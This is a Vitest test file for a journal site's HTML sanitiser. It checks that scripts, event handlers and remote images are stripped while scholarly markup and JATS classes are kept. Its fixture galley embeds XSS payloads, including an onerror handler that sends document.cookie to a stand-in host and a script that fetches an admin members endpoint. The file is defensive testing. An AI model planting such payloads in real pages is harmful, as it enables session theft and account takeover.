import { describe, expect, it } from "vitest";

import { sanitizeArticleHtml, sanitizeArticleHtmlBytes } from "../../src/lib/html-sanitize.js";
import { endMatterCounts } from "../../src/services/archive-checker.js";

/**
 * A galley as the content pipeline actually writes one, shortened.
 *
 * Every structural feature here is taken from the 1,466 real galley files in
 * `.dev-uploads/journal`, not invented: a whole HTML document rather than a
 * fragment, `<title>Full Text</title>` in the head (1,286 of them have it), and
 * the four `jats-*` wrapper divs — the only `class` attribute anywhere in the
 * corpus, and only ever on a `div`. The `<script>` and the `onerror` are the
 * part that has never been in a real file and is the reason this runs at all:
 * the pipeline is a PDF parser handling a file somebody sent the Society.
 */
const PIPELINE_GALLEY = `<!DOCTYPE html>
<html lang="en">
<head><meta charset="utf-8"><title>Full Text</title></head>
<body>
<div class="jats-provenance"><p><em>First given at the 2019 conference.</em></p></div>
<h2>Introduction</h2>
<p>The <em>Dasein</em> is not a thing.<sup>1</sup></p>
<script>fetch("/api/admin/members").then((r) => r.json());</script>
<p><img src="x" onerror="document.location='https://evil.example/'+document.cookie"></p>
<div class="jats-bios"><p>Ondine Smulders is a psychotherapist in private practice.</p></div>
<div class="jats-notes"><ol><li>A note.</li><li>Another note.</li></ol></div>
</body>
</html>`;

describe("sanitizeArticleHtml", () => {
  it("keeps small positive colspan and rowspan on cells and strips bad values", () => {
    const out = sanitizeArticleHtml(
      '<table><tr><th colspan="2">A</th><td rowspan=" 3 ">B</td><td colspan="0">C</td><td colspan="99999">D</td><td rowspan="x">E</td></tr></table>',
    )!;
    expect(out).toContain('<th colspan="2">A</th>');
    expect(out).toContain('<td rowspan="3">B</td>');
    expect(out).toContain("<td>C</td>");
    expect(out).toContain("<td>D</td>");
    expect(out).toContain("<td>E</td>");
  });

  it("strips <script> and its contents", () => {
    const out = sanitizeArticleHtml('<p>Hi</p><script>alert(1)</script>')!;
    expect(out).toContain("<p>Hi</p>");
    expect(out).not.toContain("script");
    expect(out).not.toContain("alert(1)");
  });

  it("drops event handlers and javascript: URLs", () => {
    const out = sanitizeArticleHtml('<img src="x" onerror="alert(1)"><a href="javascript:alert(1)">x</a>')!;
    expect(out).not.toContain("onerror");
    expect(out).not.toContain("javascript:");
  });

  it("removes iframes/objects and unknown/style tags", () => {
    const out = sanitizeArticleHtml('<iframe src="https://evil"></iframe><style>body{display:none}</style><p>ok</p>')!;
    expect(out).not.toMatch(/iframe|<style|display:none/);
    expect(out).toContain("<p>ok</p>");
  });

  it("keeps safe scholarly markup and hardens links with rel", () => {
    const out = sanitizeArticleHtml('<h2>T</h2><p><em>e</em> <strong>s</strong> <a href="https://x.org">link</a></p><blockquote>q</blockquote>')!;
    expect(out).toContain("<h2>T</h2>");
    expect(out).toContain("<em>e</em>");
    expect(out).toContain("<strong>s</strong>");
    expect(out).toContain("<blockquote>q</blockquote>");
    expect(out).toContain('href="https://x.org"');
    expect(out).toContain('rel="noopener nofollow ugc"');
  });

  // A reader's browser fetches nothing from a third party for an article: the
  // real galleys' pictures are all embedded (`data:`), and a remote address
  // would tell its owner who read what, and when.
  it("keeps an embedded picture and drops a remote picture's address", () => {
    const out = sanitizeArticleHtml(
      '<p><img src="data:image/jpeg;base64,/9j/4AAQ" alt="Portrait"></p>' +
        '<p><img src="https://images.example.org/fig-1.png" alt="Figure 1"><img src="http://images.example.org/fig-2.png" alt="Figure 2">' +
        '<img src="//images.example.org/fig-3.png" alt="Figure 3"><img src="HTTPS://images.example.org/fig-4.png" alt="Figure 4"></p>',
    )!;
    expect(out).toContain('<img src="data:image/jpeg;base64,/9j/4AAQ" alt="Portrait" />');
    expect(out).not.toContain("images.example.org");
    expect(out).toContain('alt="Figure 1"');
    // A link out is still a link: only pictures load without the reader asking.
    expect(sanitizeArticleHtml('<a href="https://doi.org/10.1000/1">doi</a>')).toContain('href="https://doi.org/10.1000/1"');
  });

  it("returns null for empty/whitespace/markup-only input", () => {
    expect(sanitizeArticleHtml(null)).toBeNull();
    expect(sanitizeArticleHtml("   ")).toBeNull();
    expect(sanitizeArticleHtml("<script></script>")).toBeNull();
  });
});

// ─────────────────────────────────────────────────────────────────────────────
// THE PIPELINE'S OWN HTML, which is the shape that actually reaches this code.
//
// The tests above are fragments an editor might type. Everything the journal
// stores comes out of the content pipeline instead, as a whole document — and
// the two ways a sanitiser can mangle one are both invisible from a fragment:
// a stripped `class` and a `<title>` whose text survives.
// ─────────────────────────────────────────────────────────────────────────────

describe("sanitizeArticleHtml over a pipeline galley", () => {
  it("removes the script and the handler without touching the prose", () => {
    const out = sanitizeArticleHtml(PIPELINE_GALLEY)!;
    expect(out).not.toMatch(/script|onerror|document\.cookie|evil\.example/);
    expect(out).toContain("<h2>Introduction</h2>");
    expect(out).toContain("<em>Dasein</em>");
    expect(out).toContain("<sup>1</sup>");
  });

  it("drops the document scaffolding INCLUDING the title's text", () => {
    const out = sanitizeArticleHtml(PIPELINE_GALLEY)!;
    // 🛑 A disallowed tag's TEXT is kept by default, so "Full Text" — the head's
    // title, present in 1,286 of the real galleys — would be prepended to the
    // article as body copy. A raw document hides it (a browser's UA stylesheet
    // hides <title>); a sanitised one shows it. `title` is in nonTextTags for this
    // and nothing else.
    expect(out).not.toContain("Full Text");
    expect(out).not.toMatch(/<html|<head|<body|DOCTYPE/i);
    expect(out.trimStart().startsWith("<div")).toBe(true);
  });

  it("keeps the four jats wrappers, and only those classes", () => {
    const out = sanitizeArticleHtml(PIPELINE_GALLEY)!;
    expect(out).toContain('class="jats-provenance"');
    expect(out).toContain('class="jats-bios"');
    expect(out).toContain('class="jats-notes"');
    expect(sanitizeArticleHtml('<div class="promo evil">x</div>')).not.toContain("class");
  });

  // 🛑 THE COUPLING, PROVEN RATHER THAN ASSERTED. The Archive Checker finds an
  // article's end matter by matching `class="…jats-notes…"` in `body_html`. It
  // reads the SANITISED column, so a sanitiser that drops the class does not
  // break anything visible in this file — it makes a different screen quietly
  // report that every article in the archive has no notes, no bios and no
  // provenance. Run the real counter over the real output.
  it("leaves the end-matter counts the Archive Checker reads", () => {
    const out = sanitizeArticleHtml(PIPELINE_GALLEY)!;
    expect(endMatterCounts(out)).toEqual({ notes: 2, bios: 1, provenance: 1 });
  });

  it("is idempotent, so a stored galley can be sanitised again unchanged", () => {
    const once = sanitizeArticleHtml(PIPELINE_GALLEY)!;
    expect(sanitizeArticleHtml(once)).toBe(once);
  });
});

describe("sanitizeArticleHtmlBytes", () => {
  it("cleans the stored rendition, which is served inline as text/html", () => {
    const bytes = sanitizeArticleHtmlBytes(new TextEncoder().encode(PIPELINE_GALLEY));
    const out = new TextDecoder().decode(bytes);
    expect(out).not.toMatch(/script|onerror/);
    expect(out).toContain('class="jats-notes"');
  });

  it("round-trips: the rendition and the body are the same document", () => {
    const bytes = sanitizeArticleHtmlBytes(new TextEncoder().encode(PIPELINE_GALLEY));
    expect(sanitizeArticleHtml(new TextDecoder().decode(bytes))).toBe(sanitizeArticleHtml(PIPELINE_GALLEY));
  });

  it("drops a remote picture's address from the stored rendition", () => {
    const bytes = sanitizeArticleHtmlBytes(new TextEncoder().encode('<p><img src="https://images.example.org/fig-1.png" alt="Figure 1"></p>'));
    expect(new TextDecoder().decode(bytes)).not.toContain("images.example.org");
  });

  it("gives back empty bytes rather than throwing on unusable input", () => {
    expect(sanitizeArticleHtmlBytes(new TextEncoder().encode("<script>alert(1)</script>")).length).toBe(0);
  });
});

describe("sanitizeArticleHtml: ordered list numbering", () => {
  it("keeps type and start on an ol, drops other values and attributes", () => {
    expect(sanitizeArticleHtml('<ol type="a"><li>x</li></ol>')).toBe('<ol type="a"><li>x</li></ol>');
    expect(sanitizeArticleHtml('<ol type="I" start="3"><li>x</li></ol>')).toBe('<ol type="I" start="3" class="ol-upper"><li>x</li></ol>');
    const once = sanitizeArticleHtml('<ol type="A"><li>x</li></ol>');
    expect(sanitizeArticleHtml(once)).toBe(once);
    expect(sanitizeArticleHtml('<ol type="a" class="ol-upper"><li>x</li></ol>')).toBe('<ol type="a"><li>x</li></ol>');
    expect(sanitizeArticleHtml('<ol type="x"><li>x</li></ol>')).toBe("<ol><li>x</li></ol>");
    expect(sanitizeArticleHtml('<ol start="-1" onclick="alert(1)"><li>x</li></ol>')).toBe("<ol><li>x</li></ol>");
  });
  it("does not allow type on other tags", () => {
    expect(sanitizeArticleHtml('<ul type="a"><li>x</li></ul>')).toBe("<ul><li>x</li></ul>");
  });
});
